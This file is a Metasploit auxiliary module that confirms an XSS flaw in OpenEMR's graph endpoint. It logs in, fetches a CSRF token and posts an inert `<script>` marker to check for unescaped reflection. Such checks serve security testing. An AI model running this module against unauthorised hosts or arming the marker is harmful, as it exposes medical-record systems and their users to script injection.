##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Track Anything graph XSS (unescaped title)',
        'Description' => %q{
          Stored/DOM XSS (CWE-79) in OpenEMR prior to 8.0.0.1. The Track Anything graph AJAX
          endpoint library/ajax/graph_track_anything.php places the caller-supplied track title
          into $graph_build['title'] and emits it with json_encode(..., JSON_UNESCAPED_SLASHES)
          WITHOUT JSON_HEX_TAG, so a <script> tag (including the closing </script>) is returned
          verbatim. report.js then renders returnData.title through the Dygraph chart via innerHTML,
          executing the script. Track/item names are user-stored (Track Anything POST) and flow to
          this title, so a crafted name runs in any user's browser who views the graph. This module
          confirms the unescaped sink read-only: it POSTs a marked <script> title and verifies the
          tag is reflected verbatim in the JSON response. Nothing is stored.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-32125']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  MARKER = '<script>AMNDR32125XSS()</script>'.freeze

  def run
    cookie = do_login
    return if cookie.nil?

    token = get_csrf(cookie)
    if token.to_s.empty?
      print_error('Could not obtain csrf_token_form')
      return
    end

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'library', 'ajax', 'graph_track_anything.php'),
      'cookie' => cookie,
      'vars_post' => {
        'csrf_token_form' => token,
        'track' => MARKER.inspect,               # JSON string "<script>...</script>"
        'items' => '["x"]',
        'values' => '{"0":["1"]}',
        'dates' => '["2026-01-01"]',
        'thecheckboxes' => '["0"]'
      }
    )
    unless res
      print_error('No response from graph_track_anything.php')
      return
    end

    body = res.body.to_s
    ct = res.headers['Content-Type'].to_s
    raw = body.include?(MARKER)
    non_json = !ct.downcase.include?('application/json')

    print_status("POST graph_track_anything.php -> HTTP #{res.code}, content-type=#{ct.inspect}")
    print_status("raw <script> title reflected verbatim=#{raw}, served_as_non_json=#{non_json}")

    if raw && non_json
      print_good('CVE-2026-32125 confirmed - track title reflected verbatim as <script> in a ' \
                 'text/html response (json_encode without JSON_HEX_TAG); Dygraph renders it via ' \
                 'innerHTML. XSS.')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'Track Anything graph title unescaped XSS')
    else
      print_error('Not confirmed (no verbatim reflection or served as JSON)')
    end
  end

  def get_csrf(cookie)
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return '' unless res

    body = res.body.to_s
    if (m = body.match(/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i))
      return m[1]
    end
    if (m = body.match(/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i))
      return m[1]
    end

    ''
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
